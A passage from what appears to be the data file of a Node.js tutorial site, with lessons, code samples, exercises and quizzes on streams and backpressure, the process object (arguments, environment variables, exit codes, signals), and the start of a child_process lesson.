  } else {
    // ✅ constant memory, starts sending immediately, respects slow clients
    res.setHeader('Content-Type', 'text/csv');
    await pipeline(createReadStream('export.csv'), res).catch(() => {});
  }
}).listen(3000);`,
          lang: 'mjs',
        },
        {
          h: 'The four kinds of stream',
          p: '<table class="cmp-table"><tr><th>Type</th><th>What it does</th><th>Examples</th></tr><tr><td><b>Readable</b></td><td>A source you read from</td><td><code>fs.createReadStream</code>, <code>http.IncomingMessage</code> (req), <code>process.stdin</code></td></tr><tr><td><b>Writable</b></td><td>A destination you write to</td><td><code>fs.createWriteStream</code>, <code>http.ServerResponse</code> (res), <code>process.stdout</code></td></tr><tr><td><b>Duplex</b></td><td>Both, independently (two separate channels)</td><td><code>net.Socket</code>, a TCP connection</td></tr><tr><td><b>Transform</b></td><td>A Duplex where output is computed from input</td><td><code>zlib.createGzip()</code>, <code>crypto.createHash()</code>, a CSV parser</td></tr></table><p>All streams are EventEmitters. Each has an internal buffer whose target size is <code>highWaterMark</code>: <b>64 KiB</b> by default for byte streams since Node 22 (16 KiB before), and <b>16 objects</b> in object mode. <code>fs.createReadStream</code> also uses 64 KiB.</p>',
        },
        {
          h: 'Reading: events, flowing and paused mode',
          p: '<p>A Readable starts <b>paused</b>. It switches to <b>flowing</b> when you attach a <code>\'data\'</code> listener, call <code>.pipe()</code>, or <code>.resume()</code>. In flowing mode chunks are pushed at you as fast as they arrive; <code>.pause()</code> stops them. The key events:</p><ul><li><code>\'data\'</code> — a chunk is available (Readable).</li><li><code>\'end\'</code> — no more data will come (Readable).</li><li><code>\'finish\'</code> — all data has been flushed after <code>end()</code> (Writable).</li><li><code>\'error\'</code> — something failed. <b>Unhandled = crash</b>.</li><li><code>\'close\'</code> — the underlying resource (file descriptor, socket) is closed. Usually last.</li></ul>',
          code: `import { Readable } from 'node:stream';

const r = Readable.from(['a', 'b', 'c']);
r.on('data', (chunk) => console.log('data', chunk));
r.on('end', () => console.log('end'));
r.on('close', () => console.log('close'));
r.on('error', (err) => console.error('failed', err));`,
          lang: 'mjs',
          out: `data a
data b
data c
end
close`,
          tip: 'Mixing styles (<code>\'data\'</code> events <i>and</i> <code>pipe()</code> <i>and</i> <code>for await</code>) on the same stream causes lost or duplicated chunks. Pick one way to consume a stream.',
        },
        {
          h: 'Async iteration and Readable.from',
          p: '<p>The easiest way to consume a Readable is <code>for await (const chunk of stream)</code>. It reads one chunk at a time, waits for your loop body (so backpressure is automatic), and throws stream errors into your <code>try/catch</code>. In the other direction, <code>Readable.from(iterable)</code> turns an array, generator or async generator into a stream — great for paginated APIs and tests.</p>',
          code: `import { Readable } from 'node:stream';

async function* fetchPages() {            // e.g. walking a paginated API
  for (let page = 1; page <= 3; page++) {
    yield { page, items: page * 10 };
  }
}

const stream = Readable.from(fetchPages());   // object mode automatically
for await (const chunk of stream) {
  console.log(chunk);
}
console.log(stream.readableObjectMode);`,
          lang: 'mjs',
          out: `{ page: 1, items: 10 }
{ page: 2, items: 20 }
{ page: 3, items: 30 }
true`,
        },
        {
          h: 'Backpressure: write() returns false → wait for \'drain\'',
          p: '<p>When you write faster than the destination can accept (fast disk → slow client, fast parser → slow database), the writable’s buffer fills up. <code>writable.write(chunk)</code> then returns <b><code>false</code></b>: “I took this one, but please stop.” Keep writing anyway and Node buffers everything in memory — that is how memory grows without bound. The correct response is to stop and resume on the <code>\'drain\'</code> event.</p><p><code>pipe()</code>, <code>pipeline()</code> and <code>for await</code> do this for you. You only handle it by hand when you call <code>write()</code> in a loop.</p>',
          code: `import { Writable } from 'node:stream';

// A slow consumer with a tiny 16-byte buffer, so backpressure shows up fast
const slowDb = new Writable({
  highWaterMark: 16,
  write(chunk, _enc, done) {
    setTimeout(done, 10);             // pretend each insert takes 10 ms
  },
});

const rows = Array.from({ length: 8 }, (_, i) => \`row\${i}\\n\`);   // 5 bytes each
let i = 0;

function produce() {
  while (i < rows.length) {
    const ok = slowDb.write(rows[i]);
    console.log('write', i, ok ? 'ok' : 'FULL (buffered ' + slowDb.writableLength + ' bytes)');
    i++;
    if (!ok) {
      slowDb.once('drain', () => { console.log('drain'); produce(); });
      return;                         // stop until the buffer empties
    }
  }
  slowDb.end();
}

slowDb.on('finish', () => console.log('finish: all rows written'));
produce();`,
          lang: 'mjs',
          out: `write 0 ok
write 1 ok
write 2 ok
write 3 FULL (buffered 20 bytes)
drain
write 4 ok
write 5 ok
write 6 ok
write 7 FULL (buffered 20 bytes)
drain
finish: all rows written`,
          tip: 'In async code the one-liner is <code>if (!ok) await once(writable, \'drain\')</code> using <code>once</code> from <code>node:events</code>. <code>highWaterMark</code> is a threshold, not a hard cap: the write that crosses it is still accepted (20 &gt; 16 above).',
        },
        {
          h: 'pipe() vs pipeline(): always use pipeline',
          p: '<p><code>a.pipe(b)</code> handles backpressure, but <b>not errors</b>: if <code>a</code> fails, <code>b</code> is left open (leaking a file descriptor or socket), and errors are not forwarded — you must add an <code>\'error\'</code> listener to <b>every</b> stream. <code>stream.pipeline(a, b, c, cb)</code> wires the same chain <b>and</b> destroys every stream if any of them fails, then reports the first error once. <code>pipeline</code> from <code>node:stream/promises</code> returns a promise you can <code>await</code>.</p>',
          code: `import { createReadStream, createWriteStream } from 'node:fs';
import { writeFile, stat } from 'node:fs/promises';
import { createGzip } from 'node:zlib';
import { pipeline } from 'node:stream/promises';

await writeFile('access.log', 'GET /health 200\\n'.repeat(50_000));

// gzip a file: read → compress → write, with backpressure and cleanup
await pipeline(
  createReadStream('access.log'),
  createGzip(),
  createWriteStream('access.log.gz'),
);
console.log((await stat('access.log')).size, '→', (await stat('access.log.gz')).size < 10_000);

// errors reject the promise and every stream is destroyed
try {
  await pipeline(createReadStream('missing.csv'), createWriteStream('copy.csv'));
} catch (err) {
  console.log('pipeline failed:', err.code);
}`,
          lang: 'mjs',
          out: `800000 → true
pipeline failed: ENOENT`,
          tip: 'Pass <code>{ signal }</code> as the last argument to the promise <code>pipeline</code> to cancel a long transfer with an <code>AbortController</code> (e.g. when the client disconnects).',
        },
        {
          h: 'Writing a Transform: CSV → JSON lines',
          p: '<p>A Transform implements <code>transform(chunk, encoding, callback)</code>: do work, <code>this.push()</code> zero or more outputs, then call the callback. <code>flush(callback)</code> runs once at the end — the place to emit anything you were holding back. The hard part is that <b>chunks don’t respect line boundaries</b>: keep the incomplete last line until the next chunk arrives.</p>',
          code: `import { Transform, Readable, Writable } from 'node:stream';
import { pipeline } from 'node:stream/promises';

function csvToNdjson() {
  let header = null;
  let leftover = '';                                 // partial line between chunks
  const toRow = (line) => {
    const cells = line.split(',');                   // (real CSV needs a proper parser)
    if (!header) { header = cells; return null; }
    return JSON.stringify(Object.fromEntries(header.map((h, i) => [h, cells[i]]))) + '\\n';
  };
  return new Transform({
    transform(chunk, _enc, done) {
      const lines = (leftover + chunk).split('\\n');
      leftover = lines.pop();                        // last piece may be incomplete
      for (const line of lines) {
        const out = line && toRow(line);
        if (out) this.push(out);
      }
      done();
    },
    flush(done) {                                    // end of input: the last line
      const out = leftover && toRow(leftover);
      done(null, out || undefined);
    },
  });
}

// chunks deliberately split mid-line, like real file/network chunks
const source = Readable.from(['id,name,plan\\n1,Ana,pro\\n2,Bo', 'b,free\\n3,Cy,pro']);
const sink = new Writable({
  write(chunk, _enc, done) { process.stdout.write(chunk); done(); },
});

await pipeline(source, csvToNdjson(), sink);
console.log('done');`,
          lang: 'mjs',
          out: `{"id":"1","name":"Ana","plan":"pro"}
{"id":"2","name":"Bob","plan":"free"}
{"id":"3","name":"Cy","plan":"pro"}
done`,
        },
        {
          h: 'Object mode and generator stages',
          p: '<p>By default streams carry bytes (Buffers/strings). With <code>objectMode: true</code> each chunk is any JavaScript value — a row, an event, an order — and <code>highWaterMark</code> counts <b>objects</b>. Modern <code>pipeline</code> also accepts <b>async generator functions</b> as stages, which is often simpler than a Transform class.</p>',
          code: `import { Readable, Transform, Writable } from 'node:stream';
import { pipeline } from 'node:stream/promises';

const orders = [
  { id: 1, status: 'paid', total: 12.5 },
  { id: 2, status: 'refunded', total: 3 },
  { id: 3, status: 'paid', total: 40 },
];

const onlyPaid = new Transform({
  objectMode: true,
  transform(order, _enc, done) {
    if (order.status === 'paid') this.push({ id: order.id, cents: order.total * 100 });
    done();
  },
});

const saved = [];
await pipeline(
  Readable.from(orders),
  onlyPaid,
  async function* (source) {                      // a generator stage
    for await (const o of source) yield { ...o, currency: 'EUR' };
  },
  new Writable({ objectMode: true, write(o, _e, done) { saved.push(o); done(); } }),
);
console.log(saved);`,
          lang: 'mjs',
          out: `[
  { id: 1, cents: 1250, currency: 'EUR' },
  { id: 3, cents: 4000, currency: 'EUR' }
]`,
        },
        {
          h: 'Web Streams interop',
          p: '<p>Node also implements the WHATWG <b>Web Streams</b> API (<code>ReadableStream</code>, <code>WritableStream</code>, <code>TransformStream</code>) as globals — it’s what <code>fetch()</code> response bodies use. Convert between the two worlds with <code>Readable.fromWeb()</code> / <code>Readable.toWeb()</code> (and the same on <code>Writable</code>). Node streams are still the default for Node core APIs; Web Streams matter when sharing code with browsers, Deno, Bun or edge runtimes.</p>',
          code: `import { Readable } from 'node:stream';

// Node → Web
const web = Readable.toWeb(Readable.from(['hello ', 'web ', 'streams']));
let text = '';
for await (const chunk of web) text += chunk;
console.log(text);

// Web → Node (e.g. a fetch() body piped to a file)
const res = new Response('from a fetch body');
let s = '';
for await (const c of Readable.fromWeb(res.body)) s += c;
console.log(s);`,
          lang: 'mjs',
          out: `hello web streams
from a fetch body`,
          tip: 'To save a download: <code>await pipeline(Readable.fromWeb(res.body), createWriteStream(\'file.zip\'))</code>.',
        },
      ],
      widget: 'backpressure',
      gotchas: [
        '<code>.pipe()</code> doesn’t forward errors or close the destination on failure. Use <code>pipeline()</code> (callback or promise version).',
        'Ignoring <code>write()</code> returning <code>false</code> doesn’t lose data — it buffers it all in memory, which is how a “streaming” export still runs out of RAM.',
        'Forgetting <code>\'error\'</code> handlers on a stream crashes the process (it’s an EventEmitter). <code>pipeline</code> and <code>for await</code> handle this for you.',
        'Chunk boundaries are arbitrary: a line, a JSON object or a multi-byte character can be split across chunks. Buffer the leftover between chunks.',
        'Calling the <code>transform</code>/<code>write</code> callback twice, or never, breaks the stream (an error or a hang).',
        'Default <code>highWaterMark</code> changed to 64 KiB in Node 22 (from 16 KiB). Code that tuned buffer sizes for older versions may behave differently.',
        '<code>\'finish\'</code> (Writable: all data flushed) and <code>\'end\'</code> (Readable: no more data) are different events — waiting for the wrong one hangs forever.',
      ],
      tryit: [
        { task: 'Copy <code>big.csv</code> to <code>big.csv.gz</code> with gzip compression using the promise <code>pipeline</code>, and print “done” or the error.', sol: `import { createReadStream, createWriteStream } from 'node:fs';
import { createGzip } from 'node:zlib';
import { pipeline } from 'node:stream/promises';

try {
  await pipeline(createReadStream('big.csv'), createGzip(), createWriteStream('big.csv.gz'));
  console.log('done');
} catch (err) {
  console.error('failed:', err.message);
}`, lang: 'mjs' },
        { task: 'Write an <code>uppercase()</code> Transform and use it to turn <code>process.stdin</code> into upper-case on <code>process.stdout</code>. Try <code>echo hello | node up.mjs</code>.', sol: `import { Transform } from 'node:stream';
import { pipeline } from 'node:stream/promises';

const uppercase = () => new Transform({
  transform(chunk, _enc, done) { done(null, chunk.toString().toUpperCase()); },
});
await pipeline(process.stdin, uppercase(), process.stdout);`, lang: 'mjs' },
        { task: 'Write 1,000,000 lines to <code>numbers.txt</code> with <code>createWriteStream</code>, respecting backpressure.', hint: '<code>if (!ws.write(line)) await once(ws, \'drain\')</code>', sol: `import { createWriteStream } from 'node:fs';
import { once } from 'node:events';

const ws = createWriteStream('numbers.txt');
for (let i = 1; i <= 1_000_000; i++) {
  if (!ws.write(i + '\\n')) await once(ws, 'drain');
}
ws.end();
await once(ws, 'finish');
console.log('written');`, lang: 'mjs' },
        { task: 'Count lines in a file of any size using <code>for await</code> over a read stream (count <code>\\n</code> bytes, value 10).', sol: `import { createReadStream } from 'node:fs';

let lines = 0;
for await (const chunk of createReadStream(process.argv[2])) {
  for (const byte of chunk) if (byte === 10) lines++;
}
console.log(lines);`, lang: 'mjs' },
      ],
      quiz: [
        { q: '<code>writable.write(chunk)</code> returned <code>false</code>. What should the producer do?', opts: ['Retry the same chunk', 'Stop writing and continue after the \'drain\' event', 'Call end() immediately', 'Nothing — false means the chunk was dropped'], a: 1, why: 'false means the buffer is above highWaterMark. The chunk was accepted, but you should pause until \'drain\'.' },
        { q: 'Why prefer <code>pipeline(a, b, c)</code> over <code>a.pipe(b).pipe(c)</code>?', opts: ['pipeline is faster', 'pipeline forwards errors and destroys all streams on failure', 'pipe() doesn’t handle backpressure', 'pipe() only works with files'], a: 1, why: 'Both handle backpressure, but pipe() neither propagates errors nor cleans up the other streams, leaking descriptors.' },
        { q: 'Which stream type is <code>zlib.createGzip()</code>?', opts: ['Readable', 'Writable', 'Duplex but not Transform', 'Transform'], a: 3, why: 'It reads uncompressed bytes in and produces compressed bytes out derived from that input — a Transform.' },
        { q: 'What is the default <code>highWaterMark</code> for a byte stream in Node 24?', opts: ['16 bytes', '16 KiB', '64 KiB', '1 MiB'], a: 2, why: 'Node 22 raised the default from 16 KiB to 64 KiB. Object-mode streams default to 16 objects.' },
        { q: 'A Readable emits a chunk ending in the middle of a line. In a Transform, what should you do?', opts: ['Drop the partial line', 'Keep the partial line and prepend it to the next chunk; emit it in flush() at the end', 'Throw an error', 'Call done() twice'], a: 1, why: 'Chunk boundaries are arbitrary. Carry the leftover forward and handle it in flush() when input ends.' },
        { q: 'When does a Readable switch to flowing mode?', opts: ['Immediately when created', 'When you attach a \'data\' listener, call pipe() or resume()', 'Only after highWaterMark is reached', 'When \'end\' fires'], a: 1, why: 'Readables start paused; attaching \'data\', piping, or resume() starts the flow.' },
      ],
      keywords: ['Readable', 'Writable', 'Duplex', 'Transform', 'backpressure', 'highWaterMark', 'drain', 'pipeline', 'objectMode', 'flowing mode', 'Readable.from', 'Web Streams'],
      docs: [
        ['Stream — Node.js docs', 'https://nodejs.org/api/stream.html'],
        ['stream.pipeline()', 'https://nodejs.org/api/stream.html#streampipelinesource-transforms-destination-callback'],
        ['Backpressuring in Streams', 'https://nodejs.org/en/learn/modules/backpressuring-in-streams'],
        ['Web Streams API — Node.js docs', 'https://nodejs.org/api/webstreams.html'],
        ['MDN: Streams API', 'https://developer.mozilla.org/en-US/docs/Web/API/Streams_API'],
      ],
      related: ['events', 'buffers', 'fs', 'http-server', 'iterators-generators'],
    },

    // ───────────────────────────── process-env ─────────────────────────────

    {
      id: 'process-env',
      stage: 'core',
      level: 1,
      e: '⚙️',
      title: 'process — arguments, env vars, exit codes and signals',
      one: 'The global <code>process</code> object is your program’s connection to the outside world: command-line arguments, environment variables, standard I/O, exit codes, signals and resource usage.',
      why: 'Every CLI, container and server depends on it. Get it wrong and you get bugs that only appear in production: <code>FEATURE_FLAG=false</code> treated as true, a Docker container that ignores <code>docker stop</code> for 10 seconds and is then killed, CI that reports success for a failed script, or logs cut off because <code>process.exit()</code> ran too early.',
      analogy: { e: '🎫', t: 'Your program is a passenger. <code>argv</code> is the ticket the user handed in, <code>env</code> is the luggage tag set by whoever packed the bag, <code>stdin/stdout/stderr</code> are the intercom, signals are the conductor tapping your shoulder, and the exit code is the note you leave on the seat saying how the trip went.' },
      sections: [
        {
          h: 'Command-line arguments: argv and util.parseArgs',
          p: '<p><code>process.argv</code> is an array: <code>[0]</code> is the path to <code>node</code>, <code>[1]</code> the script, and the user’s arguments start at index <b>2</b>. For anything beyond one positional argument, use the built-in <code>util.parseArgs</code> (stable since Node 20) instead of hand-parsing or adding a dependency.</p>',
          code: `// cli.mjs — run: node cli.mjs serve -p 8080 --verbose --tag api --tag beta
import { parseArgs } from 'node:util';

console.log(process.argv.slice(2));

const { values, positionals } = parseArgs({
  args: process.argv.slice(2),
  options: {
    port:    { type: 'string', short: 'p', default: '3000' },
    verbose: { type: 'boolean', short: 'v', default: false },
    tag:     { type: 'string', multiple: true },
  },
  allowPositionals: true,
});

console.log(values, positionals);
console.log(typeof values.port);   // option values are strings or booleans`,
          lang: 'mjs',
          out: `[
  'serve', '-p',
  '8080',  '--verbose',
  '--tag', 'api',
  '--tag', 'beta'
]
[Object: null prototype] {
  port: '8080',
  verbose: true,
  tag: [ 'api', 'beta' ]
} [ 'serve' ]
string`,
          tip: 'Unknown options throw an error with code <code>ERR_PARSE_ARGS_UNKNOWN_OPTION</code> — catch it and print usage. For big CLIs with subcommands and help text, libraries like <code>commander</code> or <code>yargs</code> are still handy.',
        },
        {
          h: 'Environment variables are always strings',
          p: '<p><code>process.env</code> holds the environment the process was started with: <code>PORT</code>, <code>DATABASE_URL</code>, <code>NODE_ENV</code>, secrets. Every value is a <b>string</b> (or <code>undefined</code>) — even if you assign a number or boolean, it is converted. That makes <code>if (process.env.DEBUG)</code> true for <code>DEBUG=false</code>.</p><p>Load a <code>.env</code> file without dotenv: <code>node --env-file=.env app.js</code> (Node 20.6+), <code>--env-file-if-exists</code>, or <code>process.loadEnvFile()</code> in code.</p>',
          code: `process.env.DEBUG = true;                                  // assigned a boolean...
console.log(typeof process.env.DEBUG, process.env.DEBUG);  // ...stored as a string

process.env.RETRIES = 3;
console.log(process.env.RETRIES + 1);                      // string concatenation!
console.log(Number(process.env.RETRIES) + 1);

process.env.FEATURE_X = 'false';
console.log(Boolean(process.env.FEATURE_X));               // non-empty string → true
console.log(process.env.FEATURE_X === 'true');             // compare explicitly

delete process.env.FEATURE_X;
console.log(process.env.FEATURE_X);`,
          out: `string true
31
4
true
false
undefined`,
          tip: 'Parse and validate env vars <b>once</b> at startup into a typed config object (see the config lesson), and fail fast with a clear message if something required is missing.',
        },
        {
          h: 'Exit codes: process.exitCode vs process.exit()',
          p: '<p>The exit code tells the shell, CI, Docker and Kubernetes whether you succeeded: <b>0</b> = success, anything else = failure. Node itself uses <b>1</b> for an uncaught exception, and <b>128 + signal number</b> when killed by a signal (130 for SIGINT, 143 for SIGTERM).</p><ul><li><code>process.exitCode = 1</code> — “exit with 1 <b>when you’re done</b>”. Pending writes, timers and requests finish normally. <b>Prefer this.</b></li><li><code>process.exit(1)</code> — stop <b>now</b>. Pending timers, async work and possibly buffered output (logs to a pipe!) are discarded.</li></ul>',
          code: `// report.js — fails CI if any check failed, without cutting off output
const failed = ['lint', 'types'].filter((check) => check === 'types');

for (const name of failed) console.error(\`✖ \${name} failed\`);

if (failed.length) {
  process.exitCode = 1;    // Node exits with 1 once the event loop is empty
}
setTimeout(() => console.log('still flushed: cleanup ran'), 10);`,
          out: `✖ types failed
still flushed: cleanup ran`,
          tip: 'Run <code>node report.js; echo $?</code> to see the code. A script that logs an error but exits 0 makes CI report success — always set a non-zero code on failure.',
        },
        {
          h: 'Signals: SIGINT, SIGTERM and clean shutdown',
          p: '<p>The OS tells processes to stop with <b>signals</b>. <b>SIGINT</b> is Ctrl-C in a terminal. <b>SIGTERM</b> is the polite “please stop” from <code>kill</code>, Docker, Kubernetes and systemd. <b>SIGKILL</b> (<code>kill -9</code>) cannot be caught. By default Node exits immediately on SIGINT/SIGTERM. Adding a listener <b>replaces</b> that default — you must exit yourself, after closing servers and DB pools.</p>',
          code: `const server = require('node:http').createServer((req, res) => res.end('ok')).listen(0);
console.log('ready');

function shutdown(signal) {
  console.log(\`got \${signal}, closing server\`);
  server.close(() => process.exit(0));          // stop accepting, finish in-flight requests
  setTimeout(() => process.exit(1), 10_000).unref();   // hard deadline
}
process.once('SIGINT', shutdown);
process.once('SIGTERM', shutdown);

setTimeout(() => process.kill(process.pid, 'SIGTERM'), 50);  // simulate "docker stop"`,
          out: `ready
got SIGTERM, closing server`,
          tip: 'In Docker, run <code>node</code> directly (<code>CMD ["node", "server.js"]</code>), not via <code>npm start</code> or a shell form — otherwise the signal may go to npm/sh instead of your app, and Docker kills it after the 10 s grace period. The graceful-shutdown lesson covers this fully.',
        },
        {
          h: 'process.cwd() vs __dirname',
          p: '<ul><li><code>process.cwd()</code> — the <b>current working directory</b>: where the user ran the command. Relative paths in <code>fs</code> resolve against it. <code>process.chdir()</code> changes it.</li><li><code>__dirname</code> (CJS) / <code>import.meta.dirname</code> (ESM) — the folder containing the <b>source file</b>. Never changes.</li></ul><p>A CLI that processes user files should use cwd (“the file the user meant”). Code that loads its own templates, migrations or assets should use the file’s directory.</p>',
          code: `// /home/ana/tools/cli.js, run from /home/ana/projects/shop:
//   $ node ../../tools/cli.js report.csv
const path = require('node:path');

console.log(process.cwd());                          // /home/ana/projects/shop
console.log(__dirname);                              // /home/ana/tools
console.log(path.resolve(process.argv[2]));          // /home/ana/projects/shop/report.csv
console.log(path.join(__dirname, 'templates'));      // /home/ana/tools/templates`,
        },
        {
          h: 'stdin, stdout and stderr',
          p: '<p><code>process.stdin</code> is a Readable; <code>process.stdout</code> and <code>process.stderr</code> are Writables. <code>console.log</code> writes to stdout, <code>console.error</code>/<code>console.warn</code> to stderr. Keep them separate: <b>data</b> to stdout (so it can be piped to another program), <b>logs and errors</b> to stderr.</p><ul><li><code>process.stdout.write(str)</code> writes without adding a newline.</li><li><code>process.stdout.isTTY</code> is <code>true</code> in a terminal and <code>undefined</code> when piped — use it to decide on colours or progress bars.</li></ul>',
          code: `// sum.mjs — usage: cat orders.json | node sum.mjs > total.txt
let input = '';
for await (const chunk of process.stdin) input += chunk;   // read all of stdin

const orders = JSON.parse(input);
const total = orders.reduce((sum, o) => sum + o.amount, 0);

console.error(\`processed \${orders.length} orders\`);       // log → stderr (terminal)
process.stdout.write(String(total) + '\\n');                 // data → stdout (file)`,
          lang: 'mjs',
        },
        {
          h: 'Measuring: memoryUsage, hrtime and performance.now',
          p: '<ul><li><code>process.memoryUsage()</code> — <code>rss</code> (total memory the OS gave the process), <code>heapTotal</code>/<code>heapUsed</code> (V8 JS heap), <code>external</code> and <code>arrayBuffers</code> (Buffers and other off-heap memory). All in bytes.</li><li><code>process.hrtime.bigint()</code> — monotonic nanoseconds as a <code>BigInt</code>. Not affected by system clock changes.</li><li><code>performance.now()</code> — monotonic milliseconds as a float (global, same as in browsers).</li></ul><p>Never measure durations with <code>Date.now()</code> differences — the wall clock can jump (NTP, daylight saving).</p>',
          code: `const start = process.hrtime.bigint();
const t0 = performance.now();

const data = Array.from({ length: 1_000_000 }, (_, i) => i * 2);   // some work

const ns = process.hrtime.bigint() - start;
console.log(\`took \${Number(ns) / 1e6} ms (hrtime)\`);
console.log(\`took \${(performance.now() - t0).toFixed(2)} ms (performance.now)\`);

const mb = (n) => (n / 1024 / 1024).toFixed(1) + ' MB';
const { rss, heapUsed, external } = process.memoryUsage();
console.log({ rss: mb(rss), heapUsed: mb(heapUsed), external: mb(external) });`,
        },
        {
          h: '\'exit\' vs \'beforeExit\' events',
          p: '<ul><li><code>\'beforeExit\'</code> fires when the event loop has <b>nothing left to do</b>. You may schedule more async work here (the process keeps going). It does <b>not</b> fire on <code>process.exit()</code> or uncaught exceptions.</li><li><code>\'exit\'</code> fires right before the process ends, for any reason except a fatal signal. Listeners must be <b>synchronous</b>: the event loop is already finished, so timers, promises and I/O callbacks scheduled here never run.</li></ul>',
          code: `process.on('beforeExit', (code) => {
  console.log('beforeExit — loop is empty, code', code);
});
process.on('exit', (code) => {
  console.log('exit', code);
  setTimeout(() => console.log('never runs'), 0);   // async work is ignored here
});

console.log('main done');
process.exitCode = 2;`,
          out: `main done
beforeExit — loop is empty, code 2
exit 2`,
          tip: 'Need async cleanup (flush logs, close DB)? Do it in your SIGTERM handler or after your main function resolves — not in <code>\'exit\'</code>.',
        },
      ],
      gotchas: [
        'Every <code>process.env</code> value is a string. <code>DEBUG=false</code> is truthy; <code>PORT + 1</code> is <code>\'30001\'</code>. Convert and compare explicitly.',
        '<code>process.exit()</code> stops immediately and can drop pending async work and buffered output. Prefer setting <code>process.exitCode</code> and letting Node exit naturally.',
        'Adding a <code>SIGINT</code>/<code>SIGTERM</code> listener disables the default exit — if your handler doesn’t exit, Ctrl-C stops working.',
        'User arguments start at <code>process.argv[2]</code>, not 0.',
        '<code>\'exit\'</code> listeners must be synchronous; a <code>setTimeout</code> or <code>await</code> inside them never completes.',
        'Under <code>npm start</code> or a shell-form Docker <code>CMD</code>, signals may not reach Node, so graceful shutdown never runs.',
        'Measuring time with <code>Date.now()</code> is affected by clock adjustments; use <code>performance.now()</code> or <code>process.hrtime.bigint()</code>.',
      ],
      tryit: [
        { task: 'Write a CLI <code>greet.mjs</code> that accepts <code>--name</code> (required) and <code>--shout</code> (boolean). Print usage and exit with code 2 if <code>--name</code> is missing or an unknown option is passed.', sol: `import { parseArgs } from 'node:util';

let values;
try {
  ({ values } = parseArgs({ options: { name: { type: 'string' }, shout: { type: 'boolean' } } }));
} catch (err) {
  console.error(err.message);
}
if (!values?.name) {
  console.error('usage: node greet.mjs --name <name> [--shout]');
  process.exitCode = 2;
} else {
  const msg = \`Hello, \${values.name}!\`;
  console.log(values.shout ? msg.toUpperCase() : msg);
}`, lang: 'mjs' },
        { task: 'Read <code>PORT</code> and <code>ENABLE_CACHE</code> from the environment into a config object with correct types (number, boolean) and sensible defaults. Run it with <code>PORT=8080 ENABLE_CACHE=false node cfg.js</code>.', sol: `const config = {
  port: Number(process.env.PORT ?? 3000),
  enableCache: (process.env.ENABLE_CACHE ?? 'true') === 'true',
};
if (!Number.isInteger(config.port)) throw new Error('PORT must be an integer');
console.log(config);   // { port: 8080, enableCache: false }` },
        { task: 'Make a script that keeps running (e.g. a <code>setInterval</code>) and, on Ctrl-C, prints “bye”, clears the interval and lets the process exit with code 130.', sol: `const timer = setInterval(() => console.log('working...'), 500);

process.once('SIGINT', () => {
  console.log('bye');
  clearInterval(timer);       // nothing left → the process exits by itself
  process.exitCode = 130;
});` },
        { task: 'Time how long <code>JSON.parse</code> takes on a 5 MB JSON string using <code>process.hrtime.bigint()</code>, and print the heap used before and after.', sol: `const big = JSON.stringify(Array.from({ length: 100_000 }, (_, i) => ({ id: i, name: 'user' + i, tags: ['a', 'b'] })));
const before = process.memoryUsage().heapUsed;
const t = process.hrtime.bigint();
const parsed = JSON.parse(big);
const ms = Number(process.hrtime.bigint() - t) / 1e6;
console.log(\`\${(big.length / 1e6).toFixed(1)} MB parsed in \${ms.toFixed(1)} ms\`);
console.log('heap grew by', ((process.memoryUsage().heapUsed - before) / 1e6).toFixed(1), 'MB', parsed.length);` },
      ],
      quiz: [
        { q: 'With <code>FEATURE=false node app.js</code>, what is <code>Boolean(process.env.FEATURE)</code>?', opts: ['false', 'true', 'undefined', 'It throws'], a: 1, why: 'Env vars are strings; \'false\' is a non-empty string, which is truthy. Compare with === \'true\'.' },
        { q: 'For <code>node tool.js build --prod</code>, what is <code>process.argv[2]</code>?', opts: ['\'tool.js\'', '\'build\'', '\'--prod\'', 'The path to node'], a: 1, why: 'argv[0] is the node binary, argv[1] the script path, user arguments start at index 2.' },
        { q: 'Why prefer <code>process.exitCode = 1</code> over <code>process.exit(1)</code>?', opts: ['exit() is deprecated', 'exitCode lets pending work and buffered output finish before exiting', 'exitCode exits faster', 'exit() always uses code 0'], a: 1, why: 'process.exit() terminates immediately, possibly dropping async work and unflushed output. exitCode just sets the code used when Node exits naturally.' },
        { q: 'Kubernetes sends SIGTERM to your pod. Your app has a <code>process.on(\'SIGTERM\', ...)</code> handler that only logs. What happens?', opts: ['Node exits immediately as usual', 'The process keeps running until it’s SIGKILLed after the grace period', 'Node exits with code 0', 'The log is skipped'], a: 1, why: 'A listener replaces the default exit behaviour. If it doesn’t close resources and exit, the process continues until the orchestrator sends SIGKILL.' },
        { q: 'Which code inside a <code>process.on(\'exit\')</code> handler runs?', opts: ['await db.close()', 'setTimeout(flush, 0)', 'fs.writeFileSync(\'last.log\', msg)', 'fetch(\'https://alerts\')'], a: 2, why: 'Only synchronous code runs in \'exit\'; the event loop has finished, so async operations never complete.' },
        { q: 'A process killed by SIGTERM (without a handler) exits with which code?', opts: ['0', '1', '15', '143'], a: 3, why: 'By convention a signal death is reported as 128 + signal number; SIGTERM is 15, so 143.' },
      ],
      keywords: ['process.argv', 'util.parseArgs', 'process.env', '--env-file', 'exit code', 'process.exitCode', 'SIGINT', 'SIGTERM', 'process.cwd', 'stdout / stderr', 'hrtime.bigint', 'beforeExit'],
      docs: [
        ['Process — Node.js docs', 'https://nodejs.org/api/process.html'],
        ['util.parseArgs()', 'https://nodejs.org/api/util.html#utilparseargsconfig'],
        ['Signal events', 'https://nodejs.org/api/process.html#signal-events'],
        ['Exit codes', 'https://nodejs.org/api/process.html#exit-codes'],
        ['Command-line options (--env-file)', 'https://nodejs.org/api/cli.html'],
      ],
      related: ['config', 'graceful-shutdown', 'child-process', 'path-url', 'deploy'],
    },

    // ───────────────────────────── child-process ─────────────────────────────

    {
      id: 'child-process',
      stage: 'core',
      level: 2,
      e: '👶',
      title: 'child_process — running other programs',
      one: '<code>node:child_process</code> starts other programs (git, ffmpeg, Python, another Node script) and talks to them through streams, buffered output or an IPC channel.',
      why: 'Sooner or later you need a tool that isn’t written in JavaScript: image conversion, PDF rendering, <code>git</code>, a Python model, a database dump. Picking the wrong function causes real incidents: <code>exec</code> with user input is a <b>command injection</b> hole, <code>exec</code> on large output fails with a <code>maxBuffer</code> error, and children that are never killed pile up as zombie processes.',
      analogy: { e: '🧑‍🍳', t: 'Your Node app is a head chef hiring helpers. <code>spawn</code> hires a helper and talks to them over a running intercom (streams). <code>exec</code> writes instructions on a note, hands it to a middle-man (the shell) who interprets it, and waits for one finished report. <code>fork</code> hires another chef trained like you, with a private walkie-talkie (IPC).' },
      sections: [
        {
          h: 'Four functions, one decision',
